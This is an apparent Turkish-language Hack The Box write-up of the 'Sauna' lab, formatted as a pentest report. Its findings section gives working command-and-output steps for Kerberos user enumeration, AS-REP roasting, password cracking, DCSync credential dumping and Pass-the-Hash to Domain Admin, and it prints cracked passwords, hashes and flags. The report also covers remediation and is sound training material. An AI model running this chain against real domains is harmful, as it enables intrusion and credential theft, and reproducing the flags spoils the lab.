---
title: "Hack The Box — Sauna Writeup (CRTP Formatlı Pentest Raporu)"
date: "2026-12-04"
tags: ["Active Directory", "OSINT", "AS-REP Roasting", "Credential Harvesting", "DCSync", "Pass-the-Hash", "CRTP"]
excerpt: "Kurumsal web sitesinden sızdırılan çalışan isimlerinin kullanıcı adı kuralına çevrilmesiyle başlayan; Kerberos ön kimlik doğrulaması kapalı bir hesaba karşı AS-REP Roasting, winPEAS ile bulunan önbelleğe alınmış servis hesabı parolası ve son olarak yanlış yapılandırılmış DCSync (GetChangesAll) yetkisiyle Domain Admin hash'inin ele geçirilip Pass-the-Hash ile root'a ulaşılması."
read: "15 dk"
---

> Bu writeup, sızma testi raporlama standardına (CRTP formatına) uygun şekilde hazırlanmıştır: Executive Summary, Attack Narrative, Findings & Evidence, Impact ve Remediation bölümlerini içerir. Tüm komutlar ve çıktılar eksiksiz, kopyala-yapıştır yapılabilecek haldedir.

---

## 1. Executive Summary

Bu değerlendirmede, `EGOTISTICAL-BANK.LOCAL` Active Directory ortamına karşı **sıfır kimlik bilgisiyle** başlanmış ve **Domain Controller (SAUNA) üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

Saldırı zinciri, kurumsal web sitesinin "Hakkımızda" sayfasında ifşa edilen **çalışan isimlerinin** kullanıcı adı kuralına (`ilk harf + soyadı`) çevrilmesiyle başlamıştır. Bu listeden bir hesabın **Kerberos ön kimlik doğrulamasının (pre-authentication) devre dışı** olduğu tespit edilmiş ve **AS-REP Roasting** ile hash'i offline kırılmıştır. Elde edilen kullanıcıyla sisteme girilip **winPEAS** taramasında, Windows'un kimlik bilgisi önbelleğinde (Winlogon) unutulmuş bir **servis hesabı parolası** bulunmuştur. Bu servis hesabının Active Directory üzerinde **DCSync (GetChangesAll/GetChanges) yetkisine sahip olduğu** BloodHound ile tespit edilmiş ve bu yanlış yapılandırma istismar edilerek **Domain Controller'ın NTDS veritabanı uzaktan senkronize edilmiş**, Administrator'ın NTLM hash'i elde edilmiştir. Son olarak bu hash ile **Pass-the-Hash** yapılarak Domain Controller'da tam yönetici erişimi sağlanmıştır.

**Kritiklik:** Yüksek — zincir, hiçbir açık exploit kullanılmadan; yalnızca **OSINT, zayıf Kerberos konfigürasyonu, kimlik bilgisi hijyeni eksikliği ve aşırı AD yetkilendirmesi** üzerinden Domain Admin'e eşdeğer erişime ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `SAUNA.EGOTISTICAL-BANK.LOCAL` |
| IP | `10.129.142.151` |
| Domain | `EGOTISTICAL-BANK.LOCAL` |
| İşletim Sistemi | Windows Server 2019 (Build 17763) |
| Rolü | Domain Controller |
| Başlangıç Erişimi | Yok (unauthenticated) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[Web sitesi — about.html] → çalışan isimleri ifşa (OSINT)
      │ "ad_ilk_harfi + soyadı" formatı tahmini
      ▼
[kerbrute userenum] → geçerli kullanıcı adları doğrulandı (fsmith, hsmith, administrator)
      │
      ▼
[AS-REP Roasting — GetNPUsers.py] → fsmith: Kerberos pre-auth kapalı → hash alındı
      │ hashcat (rockyou.txt)
      ▼
[fsmith:Thestrokes23] → Evil-WinRM ile ilk erişim → USER FLAG
      │ winPEAS taraması
      ▼
[Winlogon Credential Cache sızıntısı] → svc_loanmgr:Moneymakestheworldgoround!
      │ BloodHound ile ACL analizi
      ▼
[svc_loanmgr → GetChangesAll/GetChanges (DCSync hakları)]
      │
      ▼
[secretsdump.py — DCSync] → Administrator NTLM hash ele geçirildi
      │ Pass-the-Hash
      ▼
[impacket-psexec — Administrator] → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.142.151 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Egotistical Bank :: Home
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-05 02:06:25Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49667/tcp open  msrpc         Microsoft Windows RPC
49673/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc         Microsoft Windows RPC
49676/tcp open  msrpc         Microsoft Windows RPC
49696/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: SAUNA; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Standart bir Domain Controller profili + açık `80/tcp` HTTP servisi. İlk odak web uygulaması oldu.

```bash
nxc smb 10.129.142.151 --generate-hosts-file hosts
echo "10.129.142.151 SAUNA SAUNA.EGOTISTICAL-BANK.LOCAL EGOTISTICAL-BANK.LOCAL" >> /etc/hosts
```

---

### 4.2 Bulgu #1 — Web Sitesinde Çalışan İsimlerinin İfşası (OSINT / CWE-200)

```bash
ffuf -u http://10.129.142.151/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
```

```text
Images                  [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 131ms]
css                     [Status: 301, Size: 149, Words: 9, Lines: 2, Duration: 129ms]
fonts                   [Status: 301, Size: 151, Words: 9, Lines: 2, Duration: 129ms]
images                  [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 131ms]
index.html              [Status: 200, Size: 32797, Words: 15329, Lines: 684, Duration: 134ms]
```

Dizin taraması teknik açıdan fazla bir şey vermedi; siteyi manuel gezerken `about.html` sayfasında şirket çalışanlarının isimlerinin listelendiği görüldü:

```html
<!-- http://10.129.142.151/about.html -->
<div class="serve-grid test-gd mt-4">
  <img src="images/t1.jpg" alt="" class="img-fluid image1">
  <p class="mt-2">Fergus Smith</p>
</div>
<div class="serve-grid test-gd mt-4">
  <img src="images/t2.jpg" alt="" class="img-fluid image1">
  <p class="mt-2">Hugo Bear</p>
</div>
<div class="serve-grid test-gd mt-4">
  <img src="images/t3.jpg" alt="" class="img-fluid image1">
  <p class="mt-2">Steven Kerb</p>
</div>
<div class="col-sm-4 service-1-w3pvt serve-gd2">
  <div class="serve-grid test-gd mt-4">
    <img src="images/te2.jpg" alt="" class="img-fluid image1">
    <p class="mt-2">Shaun Coins</p>
  </div>
  <div class="serve-grid test-gd mt-4">
    <img src="images/te1.jpg" alt="" class="img-fluid image1">
    <p class="mt-2">Bowie Taylor</p>
  </div>
</div>
Sophie Driver
```

**Etki:** Ad-soyadlarının herkese açık şekilde yayınlanması, kurumsal kullanıcı adı kurallarına (genelde `ad_ilk_harfi + soyadı`) tahmin yoluyla ulaşmayı kolaylaştırıyor. Bu tip bilgiler saldırganlar için "ücretsiz" bir kullanıcı listesi niteliğinde.

**Destekleyici bulgu — Anonymous LDAP Bind:**
```bash
ldapsearch -x -H ldap://10.129.142.151 -b 'DC=EGOTISTICAL-BANK,DC=LOCAL'
```
```text
# Hugo Smith, EGOTISTICAL-BANK.LOCAL
dn: CN=Hugo Smith,DC=EGOTISTICAL-BANK,DC=LOCAL
```

Anonim LDAP bind'ın etkin olması, bir kullanıcı nesnesinin (`Hugo Smith`) adının da LDAP üzerinden doğrudan görülebildiğini doğruladı — web sitesindeki isim listesiyle örtüşen bağımsız bir kanıt kaynağı.

---

### 4.3 Bulgu #2 — Kerberos Üzerinden Kullanıcı Adı Doğrulama (Username Enumeration)

İsimleri `ilk_harf + soyad` kuralına göre dönüştürüp Kerberos'un kullanıcı adı var/yok ayrımı yapan davranışından (pre-auth hatası farkı) faydalanarak doğruladık:

```bash
kerbrute userenum -d egotistical-bank.local --dc 10.129.142.151 /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt
```

```text
2026/12/04 14:18:36 >  [+] VALID USERNAME:	 administrator@egotistical-bank.local
2026/12/04 14:20:54 >  [+] VALID USERNAME:	 hsmith@egotistical-bank.local
2026/12/04 14:21:14 >  [+] VALID USERNAME:	 Administrator@egotistical-bank.local
2026/12/04 14:22:33 >  [+] VALID USERNAME:	 fsmith@egotistical-bank.local
```

Doğrulanan kural (`ilk harf + soyadı`) ile kalan isimleri de aynı formata çevirip `users.txt` dosyasını oluşturduk:

```text
administrator
hsmith
fsmith
skerb
sdriver
btayloy
scoins
hbear
```

**Neden:** Kerberos, `KRB_AS_REQ` isteğine var olmayan bir kullanıcı için farklı bir hata kodu döndürür (`KDC_ERR_C_PRINCIPAL_UNKNOWN`); `kerbrute` bu farkı kullanarak kimlik doğrulama denemesi yapmadan, lockout riski olmadan kullanıcı adlarını doğrulayabiliyor.

---

### 4.4 Bulgu #3 — AS-REP Roasting (Kerberos Pre-Authentication Devre Dışı)

```bash
impacket-GetNPUsers egotistical-bank.local/ -usersfile users.txt
```

```text
[-] User administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User hsmith doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:388deb69484325f3f35830676f3ddaea$37a81ba04ef235555781ad791d1b22b9ae3b013aee3cfcbca63411e1ab88e6b870d64d714949324d426ecc7b16792c15509ef8c96afb0388ca84ea410c77a59327dd13d9181147a73a6a2ead5eb8731107f0beed60b67ba7efea970366026c43ff8df29654ba4cd4d363ef119906e7aff724d1c7182aef878c6b0a0cc16fa0f8d6cf6f07810a78e005934d023b392fd357b66143451ff249c78d22cc8e49edfa70656e857dbc4b98a98e199e0c4eb2a9d59bde5b5e0c5126c997ca586fef65e6dd756c06926010b4ca0052812781b10cba67ab4fad857a101e6631956919c36e92ba6452b6b762936369e0b0121ab98afcc95fc94e7e395f818f566cca05daa9
```

**Etki:** `fsmith` hesabının `UF_DONT_REQUIRE_PREAUTH` bayrağı set edilmiş (Kerberos pre-authentication devre dışı). Bu sayede, hesabın parolasını veya herhangi bir kimlik bilgisini bilmeden, **sadece kullanıcı adını bilerek** o hesap için şifrelenmiş bir AS-REP bileti talep edebiliyoruz. Bu bilet, hesabın parolasının NTLM hash'iyle şifrelenmiş olduğundan offline kırılabilir.

```bash
hashcat -m 18200 fsmith.hash /usr/share/wordlists/rockyou.txt
```

```text
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:388deb69484325f3f35830676f3ddaea$37a81ba04ef235555781ad791d1b22b9ae3b013aee3cfcbca63411e1ab88e6b870d64d714949324d426ecc7b16792c15509ef8c96afb0388ca84ea410c77a59327dd13d9181147a73a6a2ead5eb8731107f0beed60b67ba7efea970366026c43ff8df29654ba4cd4d363ef119906e7aff724d1c7182aef878c6b0a0cc16fa0f8d6cf6f07810a78e005934d023b392fd357b66143451ff249c78d22cc8e49edfa70656e857dbc4b98a98e199e0c4eb2a9d59bde5b5e0c5126c997ca586fef65e6dd756c06926010b4ca0052812781b10cba67ab4fad857a101e6631956919c36e92ba6452b6b762936369e0b0121ab98afcc95fc94e7e395f818f566cca05daa9:Thestrokes23
```

Mod `18200` (Kerberos 5, etype 23, AS-REP) ile kırılan parola: **`Thestrokes23`** → `fsmith:Thestrokes23`

---

### 4.5 İlk Erişim ve User Flag

```bash
evil-winrm -i 10.129.142.151 -u fsmith -p Thestrokes23
```

```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\FSmith\Documents> cd ..
*Evil-WinRM* PS C:\Users\FSmith> cd Desktop
*Evil-WinRM* PS C:\Users\FSmith\Desktop> ls

    Directory: C:\Users\FSmith\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/4/2026   6:03 PM             34 user.txt

*Evil-WinRM* PS C:\Users\FSmith\Desktop> cat user.txt
f83e9b46ba11479384730df73daf6eb5
```

---

### 4.6 Bulgu #4 — Winlogon Önbelleğinde Düz Metin Servis Hesabı Parolası (CWE-522)

```powershell
powershell -ep bypass -f .\winPEAS.ps1 | Out-File -Encoding utf8 C:\Users\FSmith\Downloads\winpeas_full.txt
```

winPEAS çıktısında Credential Manager/Winlogon denetiminde şu satır dikkat çekti:

```text
=========|| Additonal Winlogon Credentials Check
EGOTISTICALBANK EGOTISTICALBANK\svc_loanmanager Moneymakestheworldgoround!
```

**Etki:** `svc_loanmgr` servis hesabının parolası, bir yöneticinin otomatik oturum açma (auto-logon) amacıyla Windows Registry'deki Winlogon anahtarına **düz metin olarak** yazılmış ve asla temizlenmemiş. winPEAS bu konumu rutin olarak tarıyor ve bulduğu her şeyi raporluyor.

```powershell
net user
```
```text
User accounts for \\

-------------------------------------------------------------------------------
Administrator            FSmith                   Guest
HSmith                   krbtgt                   svc_loanmgr
```

---

### 4.7 Bulgu #5 — Aşırı Yetkilendirilmiş Servis Hesabı: DCSync Hakları (CWE-269: Improper Privilege Management)

```bash
bloodhound-python -u svc_loanmgr -p 'Moneymakestheworldgoround!' -d egotistical-bank.local -ns 10.129.142.151 -c All
```

BloodHound verisi, aşağıdaki kritik ACL ilişkisini ortaya çıkardı:

> **`SVC_LOANMGR` kullanıcısı, `EGOTISTICAL-BANK.LOCAL` domaini üzerinde `GetChangesAll` yetkisine sahiptir.**

**Etki:** `DS-Replication-Get-Changes-All` (ve beraberindeki `DS-Replication-Get-Changes`) hakları normalde yalnızca Domain Controller'lara ve `Domain Admins`/`Enterprise Admins` gruplarına verilir. Bu hakların sıradan bir servis hesabına verilmiş olması, domaindeki **herhangi bir hesabın parola hash'ini** (krbtgt ve Administrator dahil) normal kimlik doğrulama yapmadan, bir Domain Controller'ın replikasyon trafiğini taklit ederek çekebileceğimiz anlamına geliyor. Bu saldırı tekniği **DCSync** olarak bilinir.

---

### 4.8 Bulgu #6 — DCSync Saldırısı ile Domain Admin Hash'inin Ele Geçirilmesi

```bash
impacket-secretsdump 'svc_loanmgr:Moneymakestheworldgoround!@10.129.142.151'
```

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:4a8899428cad97676ff802229e466e2c:::
EGOTISTICAL-BANK.LOCAL\HSmith:1103:aad3b435b51404eeaad3b435b51404ee:58a52d36c84fb7f5f1beab9a201db1dd:::
EGOTISTICAL-BANK.LOCAL\FSmith:1105:aad3b435b51404eeaad3b435b51404ee:58a52d36c84fb7f5f1beab9a201db1dd:::
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:1108:aad3b435b51404eeaad3b435b51404ee:9cb31797c39a9b170b04058ba2bba48c:::
SAUNA$:1000:aad3b435b51404eeaad3b435b51404ee:d2f59d50478c14de24b8fbc2140d7102:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:42ee4a7abee32410f470fed37ae9660535ac56eeb73928ec783b015d623fc657
Administrator:aes128-cts-hmac-sha1-96:a9f3769c592a8a231c3c972c4050be4e
Administrator:des-cbc-md5:fb8f321c64cea87f
krbtgt:aes256-cts-hmac-sha1-96:83c18194bf8bd3949d4d0d94584b868b9d5f2a54d3d6f3012fe0921585519f24
krbtgt:aes128-cts-hmac-sha1-96:c824894df4c4c621394c079b42032fa9
krbtgt:des-cbc-md5:c170d5dc3edfc1d9
EGOTISTICAL-BANK.LOCAL\HSmith:aes256-cts-hmac-sha1-96:5875ff00ac5e82869de5143417dc51e2a7acefae665f50ed840a112f15963324
EGOTISTICAL-BANK.LOCAL\HSmith:aes128-cts-hmac-sha1-96:909929b037d273e6a8828c362faa59e9
EGOTISTICAL-BANK.LOCAL\HSmith:des-cbc-md5:1c73b99168d3f8c7
EGOTISTICAL-BANK.LOCAL\FSmith:aes256-cts-hmac-sha1-96:8bb69cf20ac8e4dddb4b8065d6d622ec805848922026586878422af67ebd61e2
EGOTISTICAL-BANK.LOCAL\FSmith:aes128-cts-hmac-sha1-96:6c6b07440ed43f8d15e671846d5b843b
EGOTISTICAL-BANK.LOCAL\FSmith:des-cbc-md5:b50e02ab0d85f76b
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:aes256-cts-hmac-sha1-96:6f7fd4e71acd990a534bf98df1cb8be43cb476b00a8b4495e2538cff2efaacba
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:aes128-cts-hmac-sha1-96:8ea32a31a1e22cb272870d79ca6d972c
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:des-cbc-md5:2a896d16c28cf4a2
SAUNA$:aes256-cts-hmac-sha1-96:4c1d4cf4e371b751c897722988eca61efd92b33d7c6cdb61e28fa3f794964493
SAUNA$:aes128-cts-hmac-sha1-96:04013ac4adff68d7c0de8a4728ed8ae3
SAUNA$:des-cbc-md5:02a270ba0da180ae
[*] Cleaning up...
```

**Neden `RemoteOperations failed` hatası önemli değil:** Bu hata yalnızca SAM/LSA üzerinden yerel kayıt defteri okumasının (RemoteOperations) başarısız olduğunu gösteriyor; `secretsdump`, `svc_loanmgr`'ın DCSync haklarını tespit edip otomatik olarak **DRSUAPI** (directory replication) metoduna geçiyor ve asıl hedefimiz olan NTDS.DIT sırlarını bu yoldan başarıyla çekiyor.

Elde edilen kritik veri — **Administrator'ın NTLM hash'i:** `823452073d75b9d1cf70ebdf86c7f98e`

---

### 4.9 Pass-the-Hash ve Root Flag

```bash
impacket-psexec -hashes ':823452073d75b9d1cf70ebdf86c7f98e' -dc-ip 10.129.142.151 administrator@10.129.142.151
```

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Requesting shares on 10.129.142.151.....
[*] Found writable share ADMIN$
[*] Uploading file kLmssrJC.exe
[*] Opening SVCManager on 10.129.142.151.....
[*] Creating service wfWU on 10.129.142.151.....
[*] Starting service wfWU.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.973]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator> cd Desktop

C:\Users\Administrator\Desktop> dir
 Volume in drive C has no label.
 Volume Serial Number is 489C-D8FC

 Directory of C:\Users\Administrator\Desktop

07/14/2021  02:35 PM    <DIR>          .
07/14/2021  02:35 PM    <DIR>          ..
12/04/2026  06:03 PM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   7,753,265,152 bytes free

C:\Users\Administrator\Desktop> type root.txt
3b3af0d2cecb1857f3df8e2fcdbe6076
```

**Neden şifre gerekmedi:** NTLM kimlik doğrulaması, parolanın kendisini değil hash'ini kullanır; bu yüzden düz metin parolayı hiç bilmeden, doğrudan NTLM hash ile (`Pass-the-Hash`) `psexec` üzerinden SMB/DCE-RPC kimlik doğrulaması tamamlanabiliyor.

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Web sitesinde çalışan isimlerinin ifşası | Kullanıcı adı kuralının tahmin edilmesi |
| 2 | Kerberos ile kullanıcı adı doğrulama | Geçerli hesap listesinin kesinleştirilmesi |
| 3 | AS-REP Roasting (pre-auth kapalı) | `fsmith` parolasının offline kırılması (User Flag) |
| 4 | Winlogon'da düz metin parola | `svc_loanmgr` servis hesabının tam ele geçirilmesi |
| 5 | Aşırı DCSync yetkisi | Domaindeki tüm hesapların (Administrator dahil) hash'lerinin çekilmesi |
| 6 | Pass-the-Hash | Domain Controller'da tam yönetici kontrolü (Root Flag) |

**Genel Sonuç:** Zincirin ilk adımı (web sitesi OSINT) tek başına düşük risk taşısa da, zayıf Kerberos ayarları ve aşırı AD yetkilendirmesiyle birleşince **Domain Controller'ın tamamen ele geçirilmesine** kadar ilerlemiştir.

---

## 6. Remediation / Mitigation Önerileri

1. **Bilgi İfşasının Azaltılması:** Kurumsal web sitelerinde çalışan ad-soyad bilgisi yayınlanıyorsa, kullanıcı adı kuralı bu isimlerden doğrudan tahmin edilemeyecek şekilde (örn. rastgele/ayrı bir kimlik şeması) tasarlanmalı.
2. **Kerberos Pre-Authentication:** Tüm kullanıcı hesaplarında `Do not require Kerberos preauthentication` seçeneğinin **kapalı** olduğu düzenli olarak denetlenmeli (`Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True}`).
3. **Güçlü Parola Politikası:** AS-REP ile elde edilen hash, `rockyou.txt` ile saniyeler içinde kırıldı; parola karmaşıklığı ve uzunluk politikaları zorunlu kılınmalı, mümkünse MFA/Smart Card kimlik doğrulaması tercih edilmeli.
4. **Kimlik Bilgisi Hijyeni:** Otomatik oturum açma (auto-logon) amacıyla parolaların Winlogon registry anahtarına yazılması **tamamen yasaklanmalı**; bunun yerine gMSA (Group Managed Service Accounts) veya bir secrets management çözümü kullanılmalı. Mevcut sistemlerde `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` altındaki `DefaultPassword` gibi alanlar denetlenip temizlenmeli.
5. **En Az Ayrıcalık İlkesi (DCSync):** `Replicating Directory Changes` / `Replicating Directory Changes All` hakları yalnızca Domain Controller bilgisayar hesaplarına ve gerçekten ihtiyacı olan kısıtlı bir yönetici grubuna verilmeli; servis hesaplarına bu haklar **asla** tanınmamalı.
6. **ACL Denetimi:** BloodHound/PingCastle gibi araçlarla domain ACL'leri periyodik olarak taranmalı; `GetChangesAll`, `WriteDacl`, `GenericAll` gibi tehlikeli haklara sahip beklenmedik principaller (özellikle servis hesapları) tespit edilip düzeltilmeli.
7. **İzleme:** DCSync'e benzeyen replikasyon isteklerini (Event ID 4662, özel GUID'lerle) Domain Controller olmayan kaynaklardan geldiğinde alarm üretecek SIEM kuralları (örn. Microsoft ATA/Defender for Identity) devreye alınmalı.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `ffuf`, `ldapsearch`, `kerbrute`, `impacket-GetNPUsers`, `hashcat`, `evil-winrm`, `winPEAS`, `bloodhound-python`, `impacket-secretsdump`, `impacket-psexec`

### B. Flags

**User Flag:** `f83e9b46ba11479384730df73daf6eb5`
**Root Flag:** `3b3af0d2cecb1857f3df8e2fcdbe6076`
